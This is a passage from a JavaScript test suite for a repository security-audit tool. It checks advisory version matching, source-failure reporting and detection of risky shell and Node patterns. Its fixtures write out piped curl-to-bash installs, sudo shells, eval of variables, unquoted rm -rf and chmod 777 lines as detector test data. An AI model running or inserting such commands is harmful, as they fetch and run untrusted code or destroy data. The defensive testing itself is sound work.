    ...Object.fromEntries([`<script type="module" src="${J}"></script>`, `<script type="text/javascript" src="${J}"></script>`, `<link rel="preload" href="${J}">`, `<link rel="modulepreload" href="${J}">`, '<script src="https://cdn.jsdelivr.net/combine/npm/jquery@3.4.1"></script>'].map((x, i) => [`h${i}.htm`, cdn(x)])),
  };
  const s = await osv({ 'GitHub Actions:actions/checkout': [adv('GHSA-c', A, 'actions/checkout', R('0', '9'))], 'npm:jquery': [adv('GHSA-j', 'npm', 'jquery', R('0', '9.0.0'))], 'PyPI:flask': [adv('GHSA-f', 'PyPI', 'flask', R('0', '9'))], 'Bitnami:nginx': [adv('BIT-n', 'Bitnami', 'nginx', R('0', '9.0.0'))], 'Go:github.com/traefik/traefik/v3': [adv('GHSA-t', 'Go', 'github.com/traefik/traefik/v3', R('0', '9.0.0'))] });
  const r = await audit(repo(files), ['--advisory-url', s.url, '--public', 'flask']); await s.close();
  assert.deepEqual([...new Set(r.json.findings.filter((f) => f.in_range === 'yes').map((f) => f.file))].sort(), at(files).sort(), r.json.notes.join('\n'));
  assert.equal(part(r, 'advisories').status, 'complete', r.json.notes.join('\n'));
  // version files that are only named
  const named = ['yarn.lock', 'pnpm-lock.yaml', 'pnpm-workspace.yaml', 'poetry.lock', 'uv.lock', 'Pipfile.lock', 'pyproject.toml', 'Pipfile', 'setup.cfg', 'setup.py', 'bun.lock', 'bun.lockb', 'go.mod', 'Gemfile.lock', 'Cargo.lock', 'composer.lock'];
  const n = await audit(repo(Object.fromEntries(named.map((f) => [`d/${f}`, 'x\n']))));
  for (const f of named) assert.ok(n.json.notes.some((x) => x.includes(`d/${f}`)), f);
});

test('TEST-9503 a version the audit cannot compare is undecided, never not affected', async () => {
  const { affectedOf, inRange, versionSet } = await import(path.join(ROOT, '.aai/scripts/lib/security-advisories.mjs'));
  const judge = (eco, ref, a) => inRange(affectedOf({ affected: [{ package: { ecosystem: eco, name: 'p' }, ...a }] }, eco, 'p'), versionSet(ref, { npm: 'npm', PyPI: 'pip', Bitnami: 'image' }[eco] || 'action'));
  const list = (...versions) => ({ versions }); const ev = (...events) => ({ ranges: [{ type: 'ECOSYSTEM', events }] });
  const table = [
    // a listed version is the one in use, in every spelling of a prerelease
    ...['1.0.0-beta.1', '1.0.0-canary.3', '1.0.0-0', '1.0.0-rc.1', '1.0.0-alpha', '1.0.0-next.20240101', '1.0.1'].flatMap((v) => [['npm', v, list(v), 'yes'], [A, `v${v}`, list(v), 'yes'], ['npm', v, list('0.9.0', v), 'yes'], ['npm', v, list('0.9.0'), 'no'], ['npm', v, { ...list(v), ...ev({ introduced: '5.0.0' }) }, 'yes']]),
    ...[['1.0.rc1', '1.0rc1'], ['1.0-RC.1', '1.0rc1'], ['1.0c1', '1.0rc1'], ['1.0.alpha1', '1.0a1'], ['1.0', '1.0.0'], ['1.0-1', '1.0.post1'], ['1.0.rev2', '1.0.post2'], ['1!1.0', '1!1.0.0'], ['1.0.dev3', '1.0dev3'], ['v1.0', '1.0'], ['1.0a1.post2.dev3', '1.0alpha1-post2-dev3']].flatMap(([a, b]) => [['PyPI', `==${a}`, list(b), 'yes'], ['PyPI', `==${b}`, list(a), 'yes']]),
    ...[['1.0', '1.0rc1'], ['1.0', '1!1.0'], ['1.0', '1.0.post1'], ['1.0.dev1', '1.0a1']].map(([a, b]) => ['PyPI', `==${a}`, list(b), 'no']),
    // the order of versions
    ['npm', '1.0.0-beta.2', ev({ introduced: '1.0.0-beta.1' }, { fixed: '1.0.0-beta.11' }), 'yes'], ['npm', '1.0.0-beta.11', ev({ introduced: '0' }, { fixed: '1.0.0-beta.2' }), 'no'],
    ['PyPI', '==1.0rc2', ev({ introduced: '0' }, { fixed: '1.0rc10' }), 'yes'], ['PyPI', '==1.0.post1', ev({ introduced: '0' }, { fixed: '1.0' }), 'no'], ['PyPI', '==1.0.dev1', ev({ introduced: '1.0a1' }), 'no'], ['PyPI', '==1!0.1', ev({ introduced: '0' }, { fixed: '9.0' }), 'no'], ['PyPI', '==1.0b1', ev({ introduced: '1.0a2' }, { fixed: '1.0rc1' }), 'yes'],
    // a range in use against a list
    ['npm', '^2.0.0', { ...ev({ introduced: '0' }, { fixed: '2.0.0' }), ...list('2.1.0') }, 'unknown'], ['npm', '^2.0.0', { ...ev({ introduced: '0' }, { fixed: '2.0.0' }), ...list('1.0.0') }, 'no'], ['npm', '^2.0.0', list('2.1.0'), 'unknown'],
    ['PyPI', '>=1.0', { ...ev({ introduced: '0' }, { fixed: '0.5' }), ...list('3.0rc1') }, 'unknown'], ['npm', '^2.0.0', { ...ev({ introduced: '0' }, { fixed: '1.0.0' }), ...list('two') }, 'unknown'],
    // events in any order, and events that are not understood
    ['npm', '1.5.0', ev({ fixed: '2.0.0' }, { introduced: '1.0.0' }), 'yes'], ['npm', '3.5.0', ev({ introduced: '3.0.0' }, { introduced: '0' }, { fixed: '1.0.0' }, { fixed: '4.0.0' }), 'yes'], ['npm', '2.0.0', ev({ introduced: '2.0.0' }, { last_affected: '2.0.0' }), 'yes'],
    ...[ev({ introduced: '0' }, { limit: '1.0.0' }), ev({ fixed: '1.0.0' }), ev({ introduced: '0' }, { fixed: '1.0.0' }, { fixed: '2.0.0' }), ev(), ev({ introduced: '0' }, { fixed: 'abc' }), ev({ introduced: 'x' }, { fixed: '1.0.0' }), ev({ introduced: '0' }, { until: '1.0.0' }), ev(null), ev({ introduced: '1.0.0' }, { fixed: '1.0.0' }), { ranges: 'x' }, { ranges: [{ type: 'ODD', events: [{ introduced: '0' }, { fixed: '1.0.0' }] }] }, { versions: 'x' }, { versions: [5] }, {}, { versions: ['1.0.0'], ranges: [{ type: 'GIT', events: [{ introduced: '0' }] }] },
      { ranges: [{ type: 'SEMVER', events: [{ introduced: '0' }] }], database_specific: { last_known_affected_version_range: 'about 1.0' } }].map((a) => ['npm', '7.0.0', a, 'unknown']),
    // a version of either side that has no known order
    ...['1.0.0_1', '1.0.0.x', 'latest', `1.0.${'9'.repeat(20)}`].flatMap((v) => [['npm', '7.0.0', list(v), 'unknown'], ['npm', v, list('7.0.0'), 'unknown']]), ['PyPI', '==2.0-odd', list('1.0'), 'unknown'], ['PyPI', '==1.0+corp1', list('1.0'), 'unknown'], ['PyPI', '==1.0', list('1.0.x1'), 'unknown'], ['Bitnami', '1.2.3', list('1.2.3-4'), 'unknown'], ['Bitnami', '1.2.3', ev({ introduced: '0' }, { fixed: '1.2.3-4' }), 'unknown'], ['npm', '1.2.3', list('1.2.3-4'), 'no'], ['Bitnami', '1.2-rc', ev({ introduced: '1.2.0' }, { fixed: '1.3.0' }), 'unknown'], ['Bitnami', '1.2.0-dev3', ev({ introduced: '0' }, { fixed: '1.2.0' }), 'yes'],
  ];
  assert.deepEqual(table.filter(([eco, ref, a, want]) => judge(eco, ref, a) !== want).map(([eco, ref, a, want]) => `${eco} ${ref} ${JSON.stringify(a)}: ${judge(eco, ref, a)}, not ${want}`), []);
  // the same through the command: a prerelease in the lock file that the advisory lists
  const s = await osv({ 'npm:left-pad': [adv('MAL-1', 'npm', 'left-pad', [], { affected: { ranges: [], versions: ['1.0.0-beta.1'] } })] });
  const r = await audit(repo({ 'package-lock.json': JSON.stringify({ lockfileVersion: 3, packages: { 'node_modules/left-pad': { version: '1.0.0-beta.1', resolved: 'https://registry.npmjs.org/left-pad/-/left-pad-1.0.0-beta.1.tgz' } } }) }), ['--advisory-url', s.url]); await s.close();
  assert.deepEqual(r.json.findings.map((f) => [f.advisory, f.in_range, f.status]), [['MAL-1', 'yes', 'confirmed']]);
});

test('TEST-9504 an unavailable or skipped source never reads as clean', async () => {
  const dir = repo({ 'requirements.txt': 'jinja2==2.10.1\n' });
  const check = async (args, status, rc, why) => {
    const r = await audit(dir, [...args, '--public', 'jinja2']);
    assert.equal(r.rc, rc, `${why}: ${r.all}`);
    const p = part(r, 'advisories');
    assert.equal(p.status, status, why);
    assert.ok(p.reason, why);
    assert.match(r.json.verdict, /^INCOMPLETE/, why);
    assert.match(r.stdout, /INCOMPLETE/, why);
    assert.ok(!/no (known )?vulnerabilit/i.test(r.md + r.stdout), why);
    return r;
  };
  const closed = await osv({}); await closed.close();
  await check(['--advisory-url', closed.url], 'failed', 4, 'closed port');
  const answer = async (fn, why) => {
    const s = await osv({ 'PyPI:jinja2': fn });
    await check(['--advisory-url', s.url], 'failed', 4, why);
    await s.close();
  };
  await answer((res) => { res.statusCode = 500; res.end('{}'); }, 'HTTP 500 with an empty object');
  // every name that got no answer is named, however many there are
  const many = Array.from({ length: 14 }, (_, i) => `pkg-${i}`);
  const dm = repo({ 'requirements.txt': many.map((n) => `${n}==1.0\n`).join('') });
  const rm = await audit(dm, ['--advisory-url', closed.url, '--public', many.join(',')]);
  for (const n of many) assert.ok(rm.json.notes.some((x) => x.includes(`PyPI ${n} (`)), `${n} is named`);
  await answer((res) => res.end('<html>sign in</html>'), 'a page instead of JSON');
  await answer((res) => res.end('[]'), 'a JSON array');
  await answer((res) => res.end('{"vulns":"none"}'), 'vulns is not a list');
  await answer((res) => res.end('{"message":"quota"}'), 'an object that is not an OSV answer');
  await answer((res) => res.end('{"vulns":[{"summary":"no id"}]}'), 'an advisory without an id');
  await answer((res) => res.end('{"vulns":[],"next_page_token":"again"}'), 'a page token that repeats');
  await answer((res) => { res.statusCode = 302; res.setHeader('location', 'http://127.0.0.1:1/'); res.end(); }, 'a redirect');
  const off = await check(['--offline'], 'skipped', 0, 'offline');
  assert.ok(off.json.components.some((c) => c.name === 'jinja2' && c.version === '2.10.1'), 'offline still lists what would be looked up');
  const s = await osv({});
  put(dir, { 'yarn.lock': '# yarn\n', 'compose.yml': 'services:\n  x:\n    image: corp.example/thing:1\n', 'sub/package-lock.json': '{ broken' });
  git(dir, 'add', '-A');
  const r = await check(['--advisory-url', s.url], 'partial', 0, 'unsupported and unreadable inputs');
  const reason = part(r, 'advisories').reason + r.json.notes.join('\n');
  for (const name of ['yarn.lock', 'corp.example/thing', 'sub/package-lock.json']) assert.ok(reason.includes(name), name);
  await s.close();
  assert.equal((await run(dir, ['--advisory-url', 'http://advisories.example'])).rc, 2, 'plain http is loopback only');
  // offline stays skipped with a --private entry that matches nothing, and still names what would be held back
  const o2 = await audit(dir, ['--offline', '--private', 'zzz']);
  assert.equal(o2.rc, 0, o2.all); assert.equal(part(o2, 'advisories').status, 'skipped');
  assert.ok(o2.json.notes.some((n) => /--private zzz/.test(n)));
  assert.ok(o2.json.notes.some((n) => /not looked up: PyPI jinja2 \(.*--public/.test(n)), 'and why');
});

const SH = [
  '#!/usr/bin/env bash',
  'curl -fsSL https://example.com/i.sh | sh',
  'wget -qO- "$url" | tee log | sudo -n /bin/bash -s',
  'bash <(curl -s https://example.com/i.sh)',
  'sh -c "$(curl -fsSL https://example.com/i.sh)"',
  'eval "$cmd"',
  'if true; then eval $(build_it); fi',
  'rm -rf $dir/tmp',
  'cd x && rm -f "$ok" $(list) \\',
  '  other',
  'chmod -R 777 out',
  'chmod a+rwx out',
  'chmod "0666" out',
  'rm -rf "$a"',
  'rm -rf $dir/tmp',
  '/bin/rm -rf $by_path',
  '/usr/bin/curl -s https://example.com/i | sh',
  'curl -s https://example.com/i |& bash',
  'curl -s https://example.com/i | /usr/bin/env bash',
  '\\rm -rf $by_escape',
  '/bin/chmod 777 out',
  'case $k in a)rm $case_arm;; esac',
  'sh -c "$(/usr/bin/curl -fsSL https://example.com/i.sh)"',
  'bash <(/usr/bin/curl -s https://example.com/i.sh)',
  'sudo -u bob rm -rf $as_user',
  'curl -s https://example.com/i | env A=1 bash',
  'curl -s https://example.com/i | sudo -u bob -n sh',
  'curl -s https://example.com/i | \\sh',
  'env -i A=1 rm $clean_env',
  '\\eval $escaped',
  'sudo --user bob rm $long_option',
  'env --unset FOO rm $unset',
  'env -C d rm $chdir',
].join('\n');
const SH_CLEAN = [
  '#!/bin/sh',
  '# curl https://example.com | sh ; eval "$x" ; rm -rf $y ; chmod 777 z',
  'echo "curl https://example.com | sh"',
  "echo 'eval \"$x\"; rm -rf $y; chmod 777 z'",
  'cat > f <<EOF',
  'curl https://example.com | sh',
  'rm -rf $y',
  'EOF',
  'eval ls',
  'rm -rf "$a" "${b:?}/c" "$(basename "$d")" \'$e\' lit',
  'rm -f "$a" > $log 2>&1',
  'chmod 755 a; chmod u+w b; chmod +x c; chmod 1777 d; chmod o-w e; chmod o+w,+t d; chmod a+rwxt d; chmod +t,a+w d',
  'curl -s https://example.com -o f || sh other.sh',
  'curl -s https://example.com | shasum',
  'x="$(case $k in a) echo 1 ;; esac)"',
  'n=$(( (a << 2) + 1 )); perform -x $y',
  'cat <<< "$x"',
  'echo \\$x \\rm; ./my-rm $x; tools/farm $x',
].join('\n');
const JS = [
  'eval(input);',
  "const f = new Function('a', body);",
  'execSync(`curl -s ${u} | bash`);',
  'exec(`rm -rf ${dir}`);',
  'fs.chmodSync(path.join(a, b), 0o777);',
  'execSync("curl -s https://example.com |& bash");',
  'execSync(`/bin/rm -rf ${dir}`);',
  "execSync('/usr/bin/curl -s https://example.com/i | sh');",
].join('\n');
const JS_CLEAN = [
  '// eval(input); fs.chmodSync(a, 0o777)',
  "eval('1 + 1');",
  "console.log('call eval(x) or new Function(x)');",
  "execFileSync('rm', ['-rf', dir]);",
  'fs.chmodSync(a, 0o755); fs.chmodSync(d, 0o1777);',
  'medieval(x); page.eval(x);',
].join('\n');

test('TEST-9505 risky patterns are reported at their lines and the controls are not', async () => {
  const dir = repo({
    'bad.sh': SH, 'clean.sh': SH_CLEAN, 'bin/tool': '#!/bin/bash\neval "$1"\n', 'bad.mjs': JS, 'clean.mjs': JS_CLEAN,
    'open.sh': 'echo "never closed\nrm -rf $x\n', 'notes.md': 'rm -rf $x\n', 'empty.sh': '',
  });
  const r = await audit(dir);
  assert.equal(r.rc, 0, r.all);
  const risky = r.json.findings.filter((f) => f.class === 'risky-pattern');
  const lines = {};
  for (const f of risky) {
    assert.equal(f.status, 'unverified');
    assert.ok(f.id && f.severity && f.evidence && f.reason);
    const k = `${f.file} ${f.rule}`;
    lines[k] = [...(lines[k] || []), ...f.lines].sort((a, b) => a - b);
  }
  assert.deepEqual(lines, {
    'bad.sh shell-pipe-to-shell': [2, 3, 4, 5, 17, 18, 19, 23, 24, 26, 27, 28],
    'bad.sh shell-eval': [6, 7, 30],
    'bad.sh shell-rm-unquoted': [8, 9, 15, 16, 20, 22, 25, 29, 31, 32, 33],
    'bad.sh shell-chmod-broad': [11, 12, 13, 21],
    'bin/tool shell-eval': [2],
    'bad.mjs node-eval': [1, 2],
    'bad.mjs node-pipe-to-shell': [3, 6, 8],
    'bad.mjs node-rm-interpolated': [4, 7],
    'bad.mjs node-chmod-broad': [5],
  });
  // every spelling the spec names has a line here
  const each = {
    'pipe.sh shell-pipe-to-shell': ['sh', 'bash', 'dash', 'zsh', 'ksh'].flatMap((x) => [`curl u | ${x}`, `wget u | ${x} -s`]),
    'start.sh shell-rm-unquoted': ['time -p rm $x', 'exec rm $x', 'command rm $x', 'nohup rm $x', 'builtin eval; rm $x', '! rm $x', '{ rm $x; }', 'if rm $x; then :; fi', 'while rm $x; do :; done', 'true || rm $x', 'true & rm $x', '(rm $x)', 'A=1 B=2 rm $x', 'rm `ls`', 'rm $(ls)', 'rm ${x}', 'rm "$(rm $x)"', 'f() { rm $x; }', 'function g { rm $x; }', 'function h() { rm $x; }',
      ...['-u', '-g', '-h', '-p', '-C', '-r', '-t', '-T', '-U', '-D', '-R', '--user', '--group', '--host', '--prompt', '--close-from', '--role', '--type', '--command-timeout', '--other-user', '--chdir', '--chroot'].map((o) => `sudo ${o} v rm $x`),
      'sudo -nu v rm $x', 'sudo -uv rm $x', 'sudo --user=v rm $x', 'sudo A=1 rm $x', 'sudo -- rm $x', ...['-u', '-C', '--unset', '--chdir'].map((o) => `env ${o} v rm $x`), 'env --unset=v rm $x', 'sudo env A=1 rm $x'],
    'mode.sh shell-chmod-broad': ['chmod 777 f', 'chmod 0666 f', 'chmod 002 f', 'chmod o+w f', 'chmod a=rw f', 'chmod u+x,o+w f', 'chmod -R a+w f', "chmod '777' f"],
    'x.js node-chmod-broad': ['fs.chmodSync(a, 0o777);', 'fs.chmod(a, 0o666, cb);', "fs.chmodSync(a, '777');", 'await chmod(a, 0o002);'],
    'x.cjs node-eval': ['eval(x);', 'new Function(x)();', 'eval(`a${b}`);'],
    'x.mjs node-rm-interpolated': ['exec(`rm ${d}`);', 'execSync(`cd a && rm -rf "${d}"`, o);', 'exec(`sudo rm ${d}`);'],
  };
  const heads = { 'a.bash': '', sh1: '#!/bin/sh\n', bash1: '#!/usr/bin/env bash\n', dash1: '#!/bin/dash\n', zsh1: '#!/bin/zsh\n', ksh1: '#!/bin/ksh\n' };
  const er = await audit(repo({ ...Object.fromEntries(Object.entries(each).map(([k, l]) => [k.split(' ')[0], `${l.join('\n')}\n`])), ...Object.fromEntries(Object.entries(heads).map(([f, h]) => [f, `${h}rm $x\n`])), node1: '#!/usr/bin/env node\neval(x);\n', 'q.sh': 'command -v rm $x\necho rm $x\n' }));
  for (const [k, l] of Object.entries(each)) { const [f, rule] = k.split(' '); const got = er.json.findings.filter((x) => x.file === f && x.rule === rule).flatMap((x) => x.lines).sort((a, b) => a - b); assert.deepEqual(got, l.map((_, i) => i + 1), k); }
  for (const f of [...Object.keys(heads), 'node1']) assert.ok(er.json.findings.some((x) => x.file === f), f);
  assert.ok(!er.json.findings.some((x) => x.file === 'q.sh'), 'a command that is only looked for or printed');
  // every way to start a command, combined: each line is reported, or named as not judged
  const lead = ['', 'A=1 ', 'A="$(date)" ', "A='a b' ", 'A=$(date) ', 'A=`date` ', 'A="`date`" ', 'A="$x"b ', 'A+="$(a "$(b)")" ', 'A[0]="$(date)" ', 'A=(1 "$(date)") ; ', 'A=${x:-"$(date)"} ', 'time -p ', '>log ', '2>&1 ', '&>log ', '2> "$(f)" ', '</dev/null ', '<<<"$(date)" '];
  const wrap = ['', 'env ', 'env "PATH=$PATH" ', "env 'A=b c' ", 'env -u "$(id -un)" ', 'env A="$(date)" ', 'sudo ', 'sudo -u "$(id -un)" ', 'sudo -u `id -un` ', 'sudo -u $(id -un) ', 'sudo --user="$(id -un)" ', 'sudo -u "$(a "$(b)")" -n ', 'sudo "A=$x" ', 'nohup ', 'command ', 'exec ', 'sudo env "A=$(date)" '];
  const tail = { 'shell-rm-unquoted': ['rm -rf $x', '"rm" -rf $x', "'/bin/rm' $x", 'r"m" $x', 'rm "$(a)" $x', 'rm "$(rm "$y")" $x', 'rm $(a "$(b)")', 'rm "`a`" $x', 'rm `a`'], 'shell-eval': ['eval "$x"', 'eval "`a`"', 'eval `a`'], 'shell-chmod-broad': ['chmod 777 f', 'chmod -R 0777 "$(a)"'], 'shell-pipe-to-shell': ['curl u | bash', 'curl "$(a)" | sh', '"curl" u | "bash"', 'curl u | (bash)', 'bash -c "$(curl u)"', 'bash <(curl u)'] };
  const grid = {}; for (const [rule, ts] of Object.entries(tail)) grid[rule] = lead.flatMap((l) => wrap.flatMap((w) => ts.map((t) => `${l}${w}${t}`)));
  const piped = lead.flatMap((l) => wrap.map((w) => `curl u | ${l}${w}bash`)).filter((l) => !/\) ; /.test(l)); grid['shell-pipe-to-shell'].push(...piped);
  const gr = await audit(repo(Object.fromEntries(Object.entries(grid).map(([rule, l]) => [`${rule}.sh`, `${l.join('\n')}\n`]))));
  for (const [rule, l] of Object.entries(grid)) { const got = new Set(gr.json.findings.filter((f) => f.file === `${rule}.sh` && f.rule === rule).flatMap((f) => f.lines)); assert.deepEqual(l.filter((_, i) => !got.has(i + 1)), [], rule); }
  assert.equal(part(gr, 'shell patterns').status, 'best-effort'); assert.equal(part(gr, 'shell patterns').not_judged, 0, part(gr, 'shell patterns').reason);
  // a command whose name is not in the file is named, not taken for a clean one
  for (const x of ['$run rm $x', '"$tool" rm "$x"', '>log echo rm $x', '"a rm" $x', '"$run" rm -rf $x', '$run rm "$y" eval "$x"', 'sudo $opts rm $x', 'A="$(b)" "$(c)" eval "$x"', 'curl u | $sh', 'curl u | sudo "$sh" -s', '${run} /bin/chmod 777 f', 'env -S "rm $x"', 'env -S"rm $x"', 'env --split-string="rm $x"']) { const u = await audit(repo({ 'u.sh': `true\n${x}\n` })); assert.equal(part(u, 'shell patterns').status, 'best-effort', x); assert.match(part(u, 'shell patterns').reason, /not judged[^;]*u\.sh:2/, x); }
  const un = await audit(repo({ 'u.mjs': 'a();\nexecSync("$run rm $x");\n' })); assert.equal(part(un, 'node patterns').status, 'best-effort'); assert.match(part(un, 'node patterns').reason, /u\.mjs:2/);
  const calm = await audit(repo({ 'c.sh': '"$tool" --version\n$cmd a b\ncurl u | jq .\necho rm $x\nx="$(rm "$y")"\n[[ -n $x ]] && echo "$x"\n' }));
  assert.equal(part(calm, 'shell patterns').status, 'best-effort'); assert.equal(part(calm, 'shell patterns').not_judged, 0, part(calm, 'shell patterns').reason); assert.deepEqual(calm.json.findings.map((f) => `${f.rule} ${f.line}`), []);
  // the work is bounded, whatever a tracked file holds
  const slow = {
    'sudo.sh': `sudo ${'-p A=1 '.repeat(40000)}x\n`, 'env.sh': `env ${'A=b '.repeat(60000)}\n`, 'paren.sh': `${'(rm '.repeat(60000)}\n`, 'arith.sh': `${'(('.repeat(60000)}\n`, 'pipe.sh': `curl x ${'| rm $y '.repeat(30000)}\n`,
    'quoted.sh': `${'A="$(rm '.repeat(40000)}\n`, 'ticks.sh': `${'"`rm '.repeat(40000)}\n`, 'words.sh': `${'$x rm '.repeat(60000)}\n`, 'unknown.sh': `${'$x rm;'.repeat(60000)}\n`, 'pages.html': `${'<script a '.repeat(40000)}\n<script ${'a="b" '.repeat(60000)}\n<script${' '.repeat(100000)}\n`,
    'long.mjs': `${'chmod(a, '.repeat(60000)}\n`, 'exec.mjs': `${'exec(`rm `, '.repeat(20000)}\n`, 'nested.sh': `${'rm $('.repeat(60000)}\n`, 'big.sh': `# ${'x'.repeat(3 * 1024 * 1024)}\nrm $x\n`,
    'a.html': '<script '.repeat(60000), 'b.html': '<!--'.repeat(60000), 'c.html': `<a ${'x="'.repeat(60000)}`, 'requirements.txt': `a${' '.repeat(100000)}!\n${'a[,'.repeat(30000)}\n`, 'compose.yml': `${'{image: a, '.repeat(30000)}\n`,
  };
  const sl = await audit(repo(slow), undefined, undefined, [], 15); assert.equal(sl.rc, 0, `crafted files took more than 15 s of CPU time in one process: ${sl.all}`);
  assert.match(part(sl, 'shell patterns').reason, /big\.sh/, 'a file that is not read to its end is named'); assert.match(part(sl, 'node patterns').reason, /long\.mjs/);
  const same = risky.find((f) => f.file === 'bad.sh' && f.lines.includes(8));
  assert.deepEqual(same.lines, [8, 15], 'identical occurrences are one finding');
  assert.equal(part(r, 'shell patterns').status, 'best-effort');
  assert.match(part(r, 'shell patterns').reason, /open\.sh/); assert.equal(part(r, 'shell patterns').not_read, 1);
  assert.deepEqual([part(r, 'node patterns').status, part(r, 'node patterns').not_read], ['best-effort', 0]);
  assert.match(r.md, /What this audit cannot see/);
  for (const limit of [/up to a limit and named beyond it/, /best effort: an ordinary command can be missed too/, /disguised on purpose/, /sent even when another entry about it is not understood/, /NUL characters the line number/]) assert.match(r.md, limit);
  assert.ok(!r.md.includes('$dir/tmp') && !r.text.includes('$dir/tmp'), 'the report never quotes a source line');
});

test('TEST-9505 nested, joined and foreign forms are reported, or their line is named', async () => {
  const { scanShell, scanNode } = await import(path.join(ROOT, '.aai/scripts/lib/security-audit-core.mjs'));
  const RM = 'shell-rm-unquoted'; const EV = 'shell-eval'; const PIPE = 'shell-pipe-to-shell'; const CH = 'shell-chmod-broad';
  const seen = (scan, text, rule, line = 1) => { const r = scan(`${text}\n`); return r.hits.some((h) => h.rule === rule && h.line === line) ? 'reported' : r.unknown.includes(line) || !r.whole ? 'named' : 'silent'; };
  const wrong = []; const expect = (ok, what) => { if (!ok) wrong.push(what); };
  // a command inside another construct: each construct around each command
  const inner = [['rm -rf $x', RM], ['eval "$x"', EV], ['eval echo $x', EV], ['chmod 777 f', CH], ['curl u | sh', PIPE], ['rm "a b" $x', RM]];
  const around = ['v="${v:-$(@)}"', 'v=${v:-$(@)}', ': "${v:=$(@)}"', 'v="${v:-"$(@)"}"', 'v="${v#$(@)}"', 'v=${v/a/$(@)}', 'v="${v:-${w:-$(@)}}"', 'v=${v:-`@`}', 'v="${v:-`@`}"', 'v="${a[$(@)]}"', 'n=$(( $(@) + 1 ))', 'n="$(( $(@) + 1 ))"', 'n=$(( ${v:-$(@)} ))', '(( n = $(@) ))', '(( $(@) > "1" ))', 'cat <<EOF\n$(@)\nEOF', 'cat <<EOF\n`@`\nEOF', 'cat <<-EOF\n\t${v:-$(@)}\n\tEOF', 'echo ${v%%{*}; @', 'echo "${v%%\\}*}"; @', 'echo ${v#*{} ${v%\\}}; @', "echo \"${v:-it's}\"; @", "echo ${v#'}'}; @", 'echo "${v#"}"}"; @', "echo \"${v%'}'}\"; @", 'echo "${v:-"}"}"; @', 'echo "a\nb"; @', "echo 'a\nb' && @", 'coproc N { @; }', '>f @', 'echo a>f; @', 'cat<f; @', 'echo $((1<<2)); @', 'echo $(( (1+2) * 3 )); @', 'echo ${#v}; @', 'echo "$((${#v}+1))"; @', "echo $'it\\'s'; @", 'v=${v//\\"/}; @', 'v=${v//\'"\'/}; @'];
  for (const a of around) for (const [c, rule] of inner) { const text = a.replace('@', () => c); const line = text.slice(0, text.indexOf(c)).split('\n').length; expect(seen(scanShell, text, rule, line) === 'reported', text); }
  // a redirection joined to a word
  for (const [c, rule] of [['curl -s u | sh>/dev/null', PIPE], ['curl -s u|sh>/dev/null', PIPE], ['curl -s u | sh 2>&1', PIPE], ['curl -s u | sh&>f', PIPE], ['curl u>&2|bash>f', PIPE], ['rm>/dev/null -rf $x', RM], ['rm>>f $x', RM], ['rm&>f $x', RM], ['rm</dev/null $x', RM], ['rm>|f $x', RM], ['>f>g rm $x', RM], ['rm 2>f>g $x', RM], ['rm -f a>f $x', RM], ['A=1>f rm $x', RM], ['eval>f "$x"', EV], ['chmod>f 777 g', CH], ['chmod 2>f 777 g', CH], ['chmod 2> f 777 g', CH], ['sudo>f rm $x', RM], ['(curl u)>f; rm $x', RM], ['rm "a\nb" $x', RM], ['r\\\nm $x', RM], ['rm \\\n  $x', RM]]) expect(seen(scanShell, c, rule) === 'reported', c);
  for (const m of ['a+x+w', 'o+r+w', 'a-x+w', 'u+x,a=r+w', '2', '22', '00777', '=777', 'a=rwx', 'o-w+w']) expect(seen(scanShell, `chmod ${m} f`, CH) === 'reported', m);
  // read by another program, or text the shell gets later: named, not silent
  const later = ['xargs @', 'find . -exec @ \\;', 'timeout 5 @', 'nice -n 5 @', 'stdbuf -oL @', 'su -c "@"', 'ssh h "@"', "ssh h '@'", 'ssh h @', 'docker exec c sh -c "@"', 'busybox @', 'watch "@"', "trap '@' EXIT", 'trap "@" EXIT', "sh -c '@'", 'sh -c "@"', "bash -lc '@'", "eval '@'", 'echo "@" | sh', "printf '%s' '@' | bash", 'echo @ | sh -s', "sh <<'EOF'\n@\nEOF", 'bash <<EOF\n@\nEOF', "cat > f <<'EOF'\n@\nEOF", "bash <<< '@'", "c='@'; $c", 'c="@"; eval "$c"', "alias r='@'", "run '@'", 'run @', 'c=(@); "${c[@]}"', "python -c 'os.system(\"@\")'", 'v=`echo \\`@\\``', 'if [ "$(sh -c \'@\')" ]; then :; fi', "echo '@' > f", 'echo "@" >> f'];
  for (const c of ["eval 'rm&>f $x'", 'trap \'rm "a\nb" $x\' EXIT', "trap 'r\"m\" $x' EXIT", "sh -c 'v=\"${v:-$(rm $x)}\"'", 'sh -c "rm \\"a\nb\\" $x"']) expect(seen(scanShell, c, RM) !== 'silent', c);
  for (const a of later) for (const [c, rule] of [['rm -rf $x', RM], ['chmod 777 f', CH], ['curl u | sh', PIPE]]) { const text = a.replace('@', () => c); const line = text.slice(0, text.indexOf(c)).split('\n').length; if (a.includes('@ \\;') && rule === PIPE) continue; expect(seen(scanShell, text, rule, line) !== 'silent', text); }
  for (const c of ['(curl u) | sh', '{ curl u; } | sh', '{\ncurl u\n} | sh', 'if a; then curl u; fi | sh', '$dl u | sh', '"$dl" u | tee f | bash', '. <(curl u)', 'source <(curl u)', 'curl u | xargs sh -c', 'curl u | tee f | xargs bash', 'chmod $m f', 'chmod "$m" f', 'chmod -R "$(m)" f', 'chmod o=u f', '${ rm $x; }', 'curl u | (cd a; sh)', 'curl u | if a; then sh; fi', 'curl u | fish', 'sh <<EOF\n$(curl u)\nEOF', 'chmod $((0777)) f', "awk '{ system(\"rm \" $1) }'", 'curl u || a | sh', "run 'a \" rm $x'"]) { const r = scanShell(`${c}\n`); expect(r.unknown.length || r.hits.length || !r.whole, c); }
  // what is judged and quiet stays quiet
  const calm = ["trap 'rm -rf \"$t\"' EXIT", "sh -c 'rm -rf \"$1\"' sh a", 'git rm $x', 'docker rm $c', 'docker run --rm $img', 'npm rm $x', 'command -v rm $x', '[ "$1" = "rm $x" ]', 'echo "rm $x"', "printf 'rm %s' $x", 'grep "rm $x" f', '# rm $x', 'a # rm $x', 'rm -rf "${x:?}" # $y', 'rm "${x%%{*}"', 'rm -f "a">$log', 'rm -f a>"$log" b', 'rm "$x"&>$f', 'chmod "644" f', 'curl u | shasum', 'v="${v:-$(rm "$y")}"', 'n=$(( $(wc -l "$f") + 1 ))', 'cat <<EOF\n$(date) $x\nEOF', 'rm() { :; }', 'chmod a+w-w f', 'chmod 1777 f', 'echo "${v%%{*}"', 'echo "curl u | sh"', "echo 'rm $x'", "printf '%s' 'curl u | sh' >&2"];
  for (const c of calm) { const r = scanShell(`${c}\n`); expect(!r.hits.length && r.whole && !r.unknown.length, `quiet: ${c}`); }
